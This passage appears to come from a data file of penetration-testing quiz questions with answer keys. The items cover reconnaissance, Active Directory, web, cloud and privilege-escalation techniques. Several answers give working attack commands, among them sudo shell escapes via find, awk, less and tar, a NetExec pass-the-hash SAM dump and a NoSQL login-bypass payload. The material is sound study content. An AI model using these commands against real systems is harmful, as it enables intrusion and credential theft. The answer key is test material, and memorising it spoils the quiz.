      prompt: "During a Kubernetes assessment, a tester compromises a pod and finds a mounted service account token at /var/run/secrets/kubernetes.io/serviceaccount/token with cluster-admin RBAC permissions. What is the impact?",
      options: [
        "Full compromise of the Kubernetes cluster API, allowing deployment of privileged pods across all nodes",
        "Read-only access to the local container /tmp folder only",
        "Inability to make outbound DNS queries",
        "Automatic revocation of all cloud IAM users"
      ],
      answerIndex: 0,
      explanation: "Over-privileged Kubernetes service account tokens let attackers control the entire cluster via kubectl or the Kubernetes API."
    },
    {
      id: "pen-137",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which compliance framework specifically governs penetration testing and segmentation validation requirements for organizations that store, process, or transmit cardholder data?",
      options: [
        "PCI DSS",
        "FERPA",
        "COPPA",
        "DMCA"
      ],
      answerIndex: 0,
      explanation: "PCI DSS mandates annual external/internal penetration testing and network segmentation testing for cardholder data environments."
    },
    {
      id: "pen-138",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "Why should a pentest report include specific proof-of-concept evidence (sanitized screenshots, HTTP requests, and command outputs) for each finding?",
      options: [
        "So defenders can reliably reproduce the vulnerability, verify its impact, and retest after applying the fix",
        "To expose unredacted customer passwords in public",
        "To replace the executive summary completely",
        "To avoid writing remediation steps"
      ],
      answerIndex: 0,
      explanation: "Clear reproduction evidence proves exploitability and gives blue teams exact steps to validate remediation."
    },
                                                                     {
      id: "pen-139",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by Microsoft SQL Server (MSSQL), frequently enumerated for xp_cmdshell execution or NTLM hash capture:",
      answers: ["1433"],
      explanation: "TCP port 1433 is the default MSSQL listener port targeted for weak sa credentials and xp_cmdshell command execution."
    },
    {
      id: "pen-140",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform service and version detection on open ports (-sV):",
      answers: ["-sV"],
      explanation: "-sV probes open ports to determine exact service names and software versions for exploit matching."
    },
    {
      id: "pen-141",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the smtp-user-enum command below. Which SMTP command is used to ask a mail server if a specific username exists locally?",
      snippet: "smtp-user-enum -M VRFY -U users.txt -t 10.10.20.25",
      options: [
        "VRFY",
        "HELO",
        "DATA",
        "QUIT"
      ],
      answerIndex: 0,
      explanation: "The SMTP VRFY command asks the mail server to verify whether a specified mailbox or username exists."
    },
    {
      id: "pen-142",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which tool scans web applications for hidden parameters (GET/POST/JSON keys) that are not linked in the frontend HTML?",
      options: [
        "Arjun / ParamSpider",
        "Aircrack-ng",
        "Responder",
        "John the Ripper"
      ],
      answerIndex: 0,
      explanation: "Arjun brute-forces hidden HTTP query and body parameters to uncover undocumented debug or admin inputs."
    },
    {
      id: "pen-143",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration allows an attacker who has WriteDACL or GenericAll permissions over a target user object to overwrite their msDS-KeyCredentialLink attribute and authenticate as that user via PKINIT?",
      options: [
        "Shadow Credentials Attack (Whisker / PyWhisker)",
        "ARP Cache Poisoning",
        "DNS Zone Transfer",
        "VLAN Trunking Attack"
      ],
      answerIndex: 0,
      explanation: "Shadow Credentials injects an attacker-generated X.509 certificate into msDS-KeyCredentialLink to request a Kerberos TGT."
    },
    {
      id: "pen-144",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which layer-2 network attack floods a managed switch's CAM table with thousands of fake source MAC addresses so the switch fails open into hub mode and broadcasts traffic to all ports?",
      options: [
        "MAC Flooding",
        "BGP Hijacking",
        "DNS Amplification",
        "Kerberoasting"
      ],
      answerIndex: 0,
      explanation: "MAC flooding exhausts switch CAM memory, forcing frames to flood out all switch ports where a sniffer can capture them."
    },
    {
      id: "pen-145",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when an application includes a framing header oversight (missing X-Frame-Options or CSP frame-ancestors), allowing an attacker to overlay invisible buttons over a legitimate site?",
      options: [
        "Clickjacking (UI Redressing)",
        "Stored Cross-Site Scripting",
        "Blind SQL Injection",
        "Server-Side Request Forgery"
      ],
      answerIndex: 0,
      explanation: "Clickjacking loads a target webpage inside a transparent iframe to trick users into clicking hidden buttons."
    },
    {
      id: "pen-146",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the HTTP request below. A tester changes the HTTP method from POST to GET or adds X-HTTP-Method-Override: PUT to bypass an access control check. What flaw is this?",
      snippet: "GET /admin/deleteUser?id=42 HTTP/1.1 | X-HTTP-Method-Override: DELETE",
      options: [
        "HTTP Verb Tampering / Method Override Bypass",
        "Directory Traversal",
        "XML External Entity Injection",
        "Subdomain Takeover"
      ],
      answerIndex: 0,
      explanation: "HTTP verb tampering exploits web servers or WAFs that enforce authorization rules on only specific HTTP methods."
    },
    {
      id: "pen-147",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester runs sudo -l and sees (ALL) NOPASSWD: /usr/bin/find. How does the tester spawn a root shell?",
      options: [
        "Run sudo find . -exec /bin/bash -p \\; -quit",
        "Run chmod 777 /etc/shadow",
        "Delete /var/log/wtmp",
        "Restart the networking daemon"
      ],
      answerIndex: 0,
      explanation: "The find -exec flag executes commands directly; running it via sudo without password spawns an immediate root shell."
    },
    {
      id: "pen-148",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which command enumerates all stored credentials saved in the Windows Credential Manager vault (usable later with runas /savecred)?",
      snippet: "cmdkey /list",
      options: [
        "cmdkey /list",
        "ipconfig /all",
        "netstat -ano",
        "gpupdate /force"
      ],
      answerIndex: 0,
      explanation: "cmdkey /list reveals cached Windows credentials that can be abused with runas /savecred to run commands as another user."
    },
    {
      id: "pen-149",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the Responder command below. What does the -w flag enable during an internal network engagement?",
      snippet: "responder -I eth0 -wd",
      options: [
        "Starts the rogue WPAD (Web Proxy Auto-Discovery) server to capture HTTP proxy authentication hashes",
        "Wipes all Windows event logs remotely",
        "Scans wireless 5 GHz channels for hidden SSIDs",
        "Dumps Active Directory GPO XML files"
      ],
      answerIndex: 0,
      explanation: "The -w flag in Responder spins up a rogue WPAD server to intercept browser proxy auto-config requests and harvest credentials."
    },
    {
      id: "pen-150",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack exploits a design flaw in Wi-Fi Protected Setup (WPS) where an 8-digit PIN is validated in two halves (4 digits + 3 digits + checksum), reducing brute-force attempts from 100 million to 11,000?",
      options: [
        "WPS Online PIN Brute-Force Attack (Reaver / Bully)",
        "Bluetooth Bluejacking",
        "KRACK Key Reinstallation",
        "NFC Relay"
      ],
      answerIndex: 0,
      explanation: "Because WPS validates the first 4 digits and next 3 digits separately, tools like Reaver recover the WPA2 PSK in hours."
    },
    {
      id: "pen-151",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During a cloud reconnaissance phase, a tester finds an Azure Storage Blob container URL (https://windows.net) returning XML file listings publicly. What flaw is this?",
      options: [
        "Anonymous Public Read Access Enabled on an Azure Blob Container",
        "BGP Route Hijacking",
        "ARP Cache Poisoning",
        "Local SUID Binary Escalation"
      ],
      answerIndex: 0,
      explanation: "Azure Blob containers configured with Container-level anonymous read access allow anyone to enumerate and download stored blobs."
    },
    {
      id: "pen-152",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Before launching a social engineering phishing campaign during an authorized assessment, which step is critical to prevent security controls from blocking your test infrastructure prematurely?",
      options: [
        "Coordinate domain/IP allowlisting and test boundaries with the client's designated white-cell contact per the Rules of Engagement",
        "Register a domain impersonating a government law enforcement agency",
        "Send phishing emails to personal Gmail accounts of employees' family members",
        "Deploy destructive ransomware payloads to test backups"
      ],
      answerIndex: 0,
      explanation: "White-cell coordination ensures phishing simulations stay strictly within authorized employee targets and agreed boundaries."
    },
    {
      id: "pen-153",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "During post-engagement cleanup, a tester uploaded a PHP web shell (shell.php) to /var/www/html/uploads/ to prove remote code execution. What is the proper closeout procedure?",
      options: [
        "Delete shell.php, verify via HTTP GET that it returns 404 Not Found, and document removal in the cleanup log",
        "Rename shell.php to .shell.bak so it is hidden",
        "Leave shell.php in place for the client's next annual pentest",
        "Encrypt shell.php with AES-256 on the client server"
      ],
      answerIndex: 0,
      explanation: "Deleting uploaded web shells and confirming a 404 response ensures no residual backdoors remain on client systems."
    },
                                                                   {
      id: "pen-154",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by PostgreSQL databases, often tested for weak credentials or COPY FROM PROGRAM command execution:",
      answers: ["5432"],
      explanation: "TCP port 5432 is the default PostgreSQL listener port; superuser access allows OS command execution via COPY FROM PROGRAM."
    },
    {
      id: "pen-155",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to skip host discovery (ping check) and treat every target IP as online (-Pn):",
      answers: ["-Pn"],
      explanation: "-Pn bypasses ICMP/ARP host discovery so Nmap scans ports even when target firewalls block ping probes."
    },
    {
      id: "pen-156",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the ldapsearch command below. What reconnaissance task is the tester performing against the Domain Controller?",
      snippet: "ldapsearch -x -H ldap://10.10.20.10 -b dc=corp,dc=local",
      options: [
        "Performing an anonymous LDAP bind to enumerate Active Directory users, groups, and organizational units",
        "Cracking Kerberos TGS tickets offline",
        "Flooding the switch CAM table with random MACs",
        "Deauthenticating wireless clients on channel 6"
      ],
      answerIndex: 0,
      explanation: "ldapsearch -x performs simple authentication without credentials; if anonymous binds are allowed, it dumps directory objects."
    },
    {
      id: "pen-157",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which tool uses passive OSINT sources (such as PGP key servers, Bing, crt.sh, and LinkedIn) to gather employee emails, subdomains, and hostnames for a target domain?",
      snippet: "theHarvester -d target.com -b crtsh,bing",
      options: [
        "theHarvester",
        "Responder",
        "Hydra",
        "Aircrack-ng"
      ],
      answerIndex: 0,
      explanation: "theHarvester aggregates emails, subdomains, and employee names from public search engines and certificate logs."
    },
    {
      id: "pen-158",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which layer-2 attack sends spoofed ARP replies associating the tester's MAC address with the default gateway IP to intercept LAN traffic (Man-in-the-Middle)?",
      options: [
        "ARP Spoofing / ARP Cache Poisoning (arpspoof / Ettercap / Bettercap)",
        "DNS Zone Transfer",
        "BGP Route Flap",
        "Kerberoasting"
      ],
      answerIndex: 0,
      explanation: "ARP spoofing poisons local ARP caches so victims route layer-2 frames through the attacker's network interface."
    },
    {
      id: "pen-159",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which VLAN attack tags an outgoing Ethernet frame with two 802.1Q headers so the first switch strips the outer native VLAN tag and forwards the inner frame onto a restricted target VLAN?",
      options: [
        "VLAN Hopping via Double Tagging",
        "MAC Address Flooding",
        "STP Root Bridge Takeover",
        "DHCP Starvation"
      ],
      answerIndex: 0,
      explanation: "Double tagging exploits switches where the attacker's access port matches the trunk's native VLAN."
    },
    {
      id: "pen-160",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which Cross-Site Scripting (XSS) variant occurs entirely within client-side JavaScript when untrusted data from location.hash or document.URL is written unsafe into innerHTML or eval() without hitting the server?",
      options: [
        "DOM-Based XSS",
        "Stored XSS",
        "SQL Time-Based Blind Injection",
        "Server-Side Request Forgery"
      ],
      answerIndex: 0,
      explanation: "DOM-based XSS executes payloads strictly in the victim's browser DOM without ever being echoed in an HTTP server response."
    },
    {
      id: "pen-161",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the URL parameter below. Which vulnerability occurs when user input is passed unsanitized into a backend OS shell command (such as ping or nslookup)?",
      snippet: "https://router.local",
      options: [
        "OS Command Injection",
        "Cross-Site Request Forgery",
        "Clickjacking",
        "Open Redirect"
      ],
      answerIndex: 0,
      explanation: "Shell metacharacters like ;, |, or && chain arbitrary operating system commands onto vulnerable backend system() calls."
    },
    {
      id: "pen-162",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester runs sudo -l and sees (ALL) NOPASSWD: /usr/bin/awk. How does the tester escalate to root?",
      options: [
        "Run sudo awk 'BEGIN {system(\"/bin/bash\")}' to spawn a root shell",
        "Run rm -rf /tmp/*",
        "Flush DNS cache with resolvectl flush-caches",
        "Inspect active sockets with ss -tulnp"
      ],
      answerIndex: 0,
      explanation: "awk includes a built-in system() function; invoking it through sudo grants an immediate interactive root shell."
    },
    {
      id: "pen-163",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which registry autorun keys (HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run) are checked during privilege escalation audits to see if a low-privileged user can overwrite a startup binary run by administrators?",
      options: [
        "AutoRun / Startup Registry Keys",
        "Windows Firewall Inbound Rules",
        "DHCP Lease Cache",
        "DNS Client Resolver Table"
      ],
      answerIndex: 0,
      explanation: "If a binary referenced in HKLM Run keys has weak file permissions, replacing it executes attacker code when an admin logs in."
    },
    {
      id: "pen-164",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the Metasploit console command below. Which post-exploitation module searches a compromised Windows host for missing kernel/OS patches to suggest local privilege escalation exploits?",
      snippet: "run post/multi/recon/local_exploit_suggester",
      options: [
        "local_exploit_suggester",
        "portscan/tcp",
        "scanner/smb/smb_version",
        "auxiliary/sniffer/psnuffle"
      ],
      answerIndex: 0,
      explanation: "local_exploit_suggester checks target OS build numbers and patch levels against Metasploit's local privilege escalation modules."
    },
    {
      id: "pen-165",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which wireless attack sets up a fake captive portal on an Evil Twin access point asking disconnected users to re-enter their Wi-Fi WPA2 password to apply a fake router firmware update?",
      options: [
        "Evil Twin Captive Portal Phishing (Wifiphisher / Fluxion)",
        "Bluetooth Bluejacking",
        "WPS Offline PIN Hash",
        "RFID Replay"
      ],
      answerIndex: 0,
      explanation: "Captive portal Evil Twins combine deauthentication with a cloned router login page to harvest the plaintext WPA2 passphrase."
    },
    {
      id: "pen-166",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During a container audit, a tester runs capsh --print inside a container and sees CAP_SYS_ADMIN enabled along with --privileged mode. What is the primary risk?",
      options: [
        "The container can mount host block devices (/dev/sda1) or abuse cgroups release_agent to escape directly to root on the underlying host",
        "The container cannot resolve external DNS names",
        "The container's outbound bandwidth is throttled to 1 Mbps",
        "All environment variables are automatically encrypted"
      ],
      answerIndex: 0,
      explanation: "Privileged containers with CAP_SYS_ADMIN share near-full kernel privileges with the host, allowing trivial container breakout."
    },
    {
      id: "pen-167",
      domain: "Engagement Management",
      type: "mc",
      prompt: "During an engagement, a tester discovers active ransomware staging scripts and unauthorized cobalt strike beacons already present on a client domain controller. What should the tester do immediately?",
      options: [
        "Stop testing that system, preserve evidence, and immediately alert the client's emergency incident response contact",
        "Delete the threat actor's files and continue scanning quietly",
        "Wait two weeks until the final report presentation to mention it",
        "Use the threat actor's beacon to pivot into other client subnets"
      ],
      answerIndex: 0,
      explanation: "Discovering an active real-world compromise requires immediate escalation so the client can activate incident response."
    },
    {
      id: "pen-168",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "After delivering the final report, a client patches a critical SQL injection vulnerability and requests a targeted verification check to confirm the fix works. What is this phase called?",
      options: [
        "Retesting / Remediation Verification",
        "Passive OSINT Discovery",
        "Tabletop Wargaming",
        "Initial Scoping Call"
      ],
      answerIndex: 0,
      explanation: "Retesting verifies that applied patches and configuration changes completely close the reported vulnerabilities without introducing regressions."
    },
                                                                  {
      id: "pen-169",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by Telnet, an unencrypted remote terminal protocol often flagged for cleartext credential exposure:",
      answers: ["23"],
      explanation: "TCP port 23 is the standard Telnet port; all keystrokes and credentials travel in plaintext across the wire."
    },
    {
      id: "pen-170",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to perform a TCP SYN stealth scan (half-open scan sending SYN and resetting upon SYN/ACK):",
      answers: ["-sS"],
      explanation: "-sS is Nmap's default privileged scan, completing only the first two steps of the TCP handshake before sending RST."
    },
    {
      id: "pen-171",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the dnsrecon command below. What reconnaissance task is the tester executing?",
      snippet: "dnsrecon -d example.com -t brt -D subdomains.txt",
      options: [
        "Brute-forcing subdomains against DNS servers using a wordlist",
        "Poisoning local LLMNR name resolution queries",
        "Dumping Windows SAM password hashes over SMB",
        "Cracking WPA2 PMKID hashes offline"
      ],
      answerIndex: 0,
      explanation: "dnsrecon with -t brt performs active DNS subdomain brute-forcing using the specified dictionary file."
    },
    {
      id: "pen-172",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which Windows command-line utility queries RPC endpoints on a target host (TCP 135/445) and can enumerate domain users and password policies when null sessions are permitted?",
      snippet: "rpcclient -U '' -N 10.10.20.10",
      options: [
        "rpcclient",
        "aircrack-ng",
        "john",
        "kismet"
      ],
      answerIndex: 0,
      explanation: "rpcclient connects to MSRPC interfaces to run commands like enumdomusers and getdompwinfo over null or authenticated sessions."
    },
    {
      id: "pen-173",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which layer-2 attack floods a DHCP server with spoofed DHCP DISCOVER requests using randomized client MAC addresses until the IP address pool is exhausted?",
      options: [
        "DHCP Starvation",
        "ARP Cache Poisoning",
        "BGP Route Hijacking",
        "Kerberoasting"
      ],
      answerIndex: 0,
      explanation: "DHCP starvation depletes all available DHCP leases, often paired with a rogue DHCP server to assign a malicious gateway."
    },
    {
      id: "pen-174",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory misconfiguration occurs when an account has Unconstrained Delegation enabled (TRUSTED_FOR_DELEGATION), allowing an attacker who compromises that host to harvest TGTs of any user who authenticates to it?",
      options: [
        "Kerberos Unconstrained Delegation TGT Harvesting",
        "DNS Zone Transfer",
        "SMTP Open Relay",
        "VLAN Double Tagging"
      ],
      answerIndex: 0,
      explanation: "Hosts with Unconstrained Delegation cache incoming users' Ticket Granting Tickets in LSASS memory, enabling immediate domain escalation if a Domain Admin connects."
    },
    {
      id: "pen-175",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which web vulnerability occurs when two servers in a chain (such as a reverse proxy/CDN and a backend web server) disagree on where one HTTP request ends and the next begins due to conflicting Content-Length and Transfer-Encoding headers?",
      options: [
        "HTTP Request Smuggling (CL.TE / TE.CL)",
        "Stored Cross-Site Scripting",
        "Directory Traversal",
        "Clickjacking"
      ],
      answerIndex: 0,
      explanation: "HTTP Request Smuggling desynchronizes front-end and back-end servers, letting attackers poison web caches or hijack other users' requests."
    },
    {
      id: "pen-176",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the GraphQL query below. A tester sends __schema introspection queries to a production /graphql endpoint and retrieves the entire API schema including hidden admin mutations. What flaw is this?",
      snippet: "query { __schema { types { name fields { name } } } }",
      options: [
        "GraphQL Introspection Enabled in Production",
        "ARP Spoofing",
        "SMB Null Session",
        "WPS PIN Brute-Force"
      ],
      answerIndex: 0,
      explanation: "Leaving GraphQL introspection enabled in production exposes every query, mutation, and internal data type to attackers."
    },
    {
      id: "pen-177",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On a compromised Linux host, a tester runs sudo -l and sees (ALL) NOPASSWD: /usr/bin/less. How does the tester escalate to root?",
      options: [
        "Run sudo less /etc/profile and type !/bin/bash inside the pager prompt",
        "Run chmod 444 /etc/hosts",
        "Flush DNS cache with systemd-resolve --flush-caches",
        "Restart the cron daemon"
      ],
      answerIndex: 0,
      explanation: "Terminal pagers like less and more support shell escapes via !command when launched with elevated sudo privileges."
    },
    {
      id: "pen-178",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Windows, which service permission misconfiguration (checked via accesschk.exe or PowerUp) allows a standard user to run sc config <service> binpath= C:\\temp\\shell.exe and restart the service as SYSTEM?",
      options: [
        "SERVICE_CHANGE_CONFIG / Weak Service ACL Permissions",
        "Unquoted Service Path",
        "AlwaysInstallElevated",
        "Pass-the-Ticket"
      ],
      answerIndex: 0,
      explanation: "If non-admin users hold SERVICE_CHANGE_CONFIG on a SYSTEM service, they can overwrite its binary path and execute arbitrary commands as SYSTEM."
    },
    {
      id: "pen-179",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the certipy command below. What Active Directory component is the pentester auditing?",
      snippet: "certipy find -u j.doe@corp.local -p Winter2026! -dc-ip 10.10.20.10 -vulnerable",
      options: [
        "Active Directory Certificate Services (AD CS) templates and CAs for ESC1-ESC13 privilege escalation flaws",
        "Linux SUID binaries and cron jobs",
        "Wireless WPA3 4-way handshakes",
        "AWS S3 public bucket policies"
      ],
      answerIndex: 0,
      explanation: "Certipy enumerates AD CS Certificate Authorities and templates to highlight misconfigured enrollment rights."
    },
    {
      id: "pen-180",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "Which short-range wireless attack captures and relays authentication signals from a contactless smartcard or key fob to an entry reader located elsewhere?",
      options: [
        "RFID / NFC Relay Attack (Proxmark3 / Flipper Zero)",
        "KRACK Key Reinstallation",
        "DNS Amplification",
        "SQL UNION Injection"
      ],
      answerIndex: 0,
      explanation: "RFID/NFC relay and cloning tools read unencrypted badge UIDs (such as legacy 125 kHz HID Prox) to emulate physical access cards."
    },
    {
      id: "pen-181",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "During a cloud pentest, a tester finds an AWS IAM policy attached to a compromised user containing Action: sts:AssumeRole and Resource: *. What does this allow?",
      options: [
        "Assuming any assumable IAM role in the account whose trust policy permits it, potentially escalating to administrative privileges",
        "Resetting the physical server BIOS password",
        "Sniffing local Ethernet traffic on the tester's home router",
        "Cracking NTLM hashes with GPU acceleration"
      ],
      answerIndex: 0,
      explanation: "Wildcard sts:AssumeRole permissions allow lateral movement across privileged roles whenever trust relationships allow."
    },
    {
      id: "pen-182",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which legal agreement protects the confidentiality of sensitive client data, vulnerability findings, and proprietary architecture shared before and during a penetration test?",
      options: [
        "Non-Disclosure Agreement (NDA)",
        "Border Gateway Protocol (BGP)",
        "Common Vulnerability Scoring System (CVSS)",
        "Service Level Agreement (SLA)"
      ],
      answerIndex: 0,
      explanation: "An NDA legally binds the testing firm to keep all client vulnerabilities, credentials, and business data strictly confidential."
    },
    {
      id: "pen-183",
      domain: "Reporting & Cleanup",
      type: "mc",
      prompt: "When presenting pentest findings to technical engineering leads during the readout meeting, which detail helps them prioritize remediation most efficiently?",
      options: [
        "Demonstrating the end-to-end attack chain showing how chained low/medium findings led to critical domain compromise",
        "Reading raw Nmap XML output line by line for two hours",
        "Withholding remediation guidance until a second contract is signed",
        "Blaming individual developers by name in the slide deck"
      ],
      answerIndex: 0,
      explanation: "Attack-path storytelling shows engineers exactly which choke-point controls break the entire kill chain."
    },
                                                                    {
      id: "pen-184",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the default TCP port number used by DNS zone transfers (AXFR) and large DNS responses:",
      answers: ["53"],
      explanation: "Port 53 handles DNS; standard queries use UDP 53 while zone transfers (AXFR) run over TCP 53."
    },
    {
      id: "pen-185",
      domain: "Reconnaissance & Enumeration",
      type: "recall",
      prompt: "Type the Nmap flag used to load a specific NSE script or category (--script=vuln):",
      answers: ["--script"],
      explanation: "The --script flag runs targeted Nmap Scripting Engine scripts like smb-vuln-ms17-010 or http-enum."
    },
    {
      id: "pen-186",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Review the dirsearch command below. What does -e php,bak,txt instruct the scanner to append?",
      snippet: "dirsearch -u https://example.com -e php,bak,txt",
      options: [
        "Testing candidate filenames with .php, .bak, and .txt extensions to find hidden scripts and backups",
        "Encrypting all outbound HTTP traffic with AES-256",
        "Enumerating Active Directory Domain Admins via LDAP",
        "Scanning UDP ports 1 through 1024"
      ],
      answerIndex: 0,
      explanation: "Appending backup extensions like .bak and .txt uncovers exposed source code backups and config files."
    },
    {
      id: "pen-187",
      domain: "Reconnaissance & Enumeration",
      type: "mc",
      prompt: "Which passive OSINT technique inspects public Certificate Transparency logs (crt.sh) to find internal or staging hostnames?",
      options: [
        "Certificate Transparency Log Enumeration",
        "ARP Cache Poisoning",
        "SYN Flood Port Scanning",
        "SMB Null Session Brute-Force"
      ],
      answerIndex: 0,
      explanation: "Publicly trusted TLS certificates are logged in CT logs, revealing dev, staging, and VPN subdomains."
    },
    {
      id: "pen-188",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which Active Directory attack sets msDS-AllowedToActOnBehalfOfOtherIdentity on a computer object to a controlled machine account?",
      options: [
        "Resource-Based Constrained Delegation (RBCD) Abuse",
        "DNS Zone Transfer",
        "DHCP Starvation",
        "Bluejacking"
      ],
      answerIndex: 0,
      explanation: "Modifying msDS-AllowedToActOnBehalfOfOtherIdentity lets an attacker-controlled machine impersonate admins to that computer."
    },
    {
      id: "pen-189",
      domain: "Network & Active Directory Attacks",
      type: "mc",
      prompt: "Which layer-2 attack sends forged STP BPDUs with a lower bridge priority to become the Root Bridge and intercept traffic?",
      options: [
        "STP Root Bridge Takeover (Yersinia)",
        "BGP Route Flap",
        "Kerberoasting",
        "DNS Sinkholing"
      ],
      answerIndex: 0,
      explanation: "Claiming the STP Root Bridge role forces switches to recalculate spanning trees and route trunk traffic through the attacker."
    },
    {
      id: "pen-190",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Which flaw occurs when a CORS policy blindly reflects arbitrary Origin headers with Access-Control-Allow-Credentials: true?",
      options: [
        "Misconfigured CORS Allowing Cross-Origin Authenticated Data Theft",
        "Directory Traversal",
        "Clickjacking",
        "SQL Time-Based Blind Injection"
      ],
      answerIndex: 0,
      explanation: "Reflecting arbitrary origins with credentials enabled lets malicious sites read sensitive API responses from logged-in users."
    },
    {
      id: "pen-191",
      domain: "Web Application Exploitation",
      type: "mc",
      prompt: "Review the NoSQL injection payload below sent to a MongoDB login endpoint. What is the tester doing?",
      snippet: "POST /api/login | username: admin, password: {$ne: null}",
      options: [
        "Bypassing authentication by matching any password document not equal ($ne) to null",
        "Performing a DNS zone transfer over TCP 53",
        "Poisoning local ARP caches on the web server subnet",
        "Cracking bcrypt hashes using rainbow tables"
      ],
      answerIndex: 0,
      explanation: "MongoDB query operators like $ne injected via JSON bodies bypass password equality checks when unsanitized."
    },
    {
      id: "pen-192",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "On Linux, sudo -l shows (ALL) NOPASSWD: /usr/bin/tar. How does the tester spawn a root shell?",
      options: [
        "Run sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash",
        "Run chmod 644 /etc/passwd",
        "Flush DNS cache with resolvectl flush-caches",
        "Inspect listening ports with ss -tuln"
      ],
      answerIndex: 0,
      explanation: "GNU tar supports --checkpoint-action=exec= commands, granting root shell execution when run via sudo."
    },
    {
      id: "pen-193",
      domain: "Post-Exploitation & Privilege Escalation",
      type: "mc",
      prompt: "Which Windows technique injects shellcode or a reflective DLL into the memory of a running process (explorer.exe) without touching disk?",
      options: [
        "Process Injection / Reflective DLL Injection",
        "Unquoted Service Path Hijacking",
        "ARP Cache Poisoning",
        "DHCP Starvation"
      ],
      answerIndex: 0,
      explanation: "In-memory process injection evades disk-based AV scans and blends C2 traffic inside trusted Windows processes."
    },
    {
      id: "pen-194",
      domain: "Tools & Command Recognition",
      type: "mc",
      prompt: "Review the netexec command below. What does --sam instruct NetExec to perform once local admin access is verified?",
      snippet: "nxc smb 10.10.20.15 -u Administrator -H 8846f7eaee8fb117ad06bdd830b7586c --sam",
      options: [
        "Dump local SAM database NTLM password hashes remotely over SMB",
        "Scan wireless 2.4 GHz channels for hidden SSIDs",
        "Generate an SSL/TLS certificate signing request",
        "Perform a passive Google Dork search"
      ],
      answerIndex: 0,
      explanation: "NetExec's --sam flag extracts local account NTLM hashes from the target SAM registry hive."
    },
    {
      id: "pen-195",
      domain: "Wireless & Mobile Attacks",
      type: "mc",
      prompt: "A tester decompiles an Android APK with jadx/apktool and finds hardcoded AWS keys inside strings.xml. What methodology is this?",
      options: [
        "Static Application Security Testing (SAST) / Reverse Engineering",
        "Dynamic Runtime Hooking with Frida",
        "Bluetooth Bluejacking",
        "Wireless Deauthentication Flood"
      ],
      answerIndex: 0,
      explanation: "Decompiling APKs with jadx/apktool to inspect code and resources without running the app is static analysis."
    },
    {
      id: "pen-196",
      domain: "Cloud & Container Security",
      type: "mc",
      prompt: "A tester finds an exposed Kubernetes Kubelet API on TCP port 10250 allowing anonymous requests. What is the risk?",
      options: [
        "Attackers can query running pods and execute arbitrary commands inside containers via the Kubelet /run endpoint",
        "Read-only access to public marketing DNS records only",
        "Automatic rotation of all AWS KMS encryption keys",
        "Blocking of all outbound ICMP echo requests"
      ],
      answerIndex: 0,
      explanation: "An unauthenticated Kubelet API (port 10250) lets attackers list pods and invoke remote command execution."
    },
    {
      id: "pen-197",
      domain: "Engagement Management",
      type: "mc",
      prompt: "Which pre-engagement document formally authorizes simulated attacks against client systems, protecting testers from unauthorized access liability?",
      options: [
        "Statement of Work (SOW) / MSA with Signed Authorization Letter",
        "Certificate Revocation List (CRL)",
        "Border Gateway Protocol (BGP) Peering Agreement",
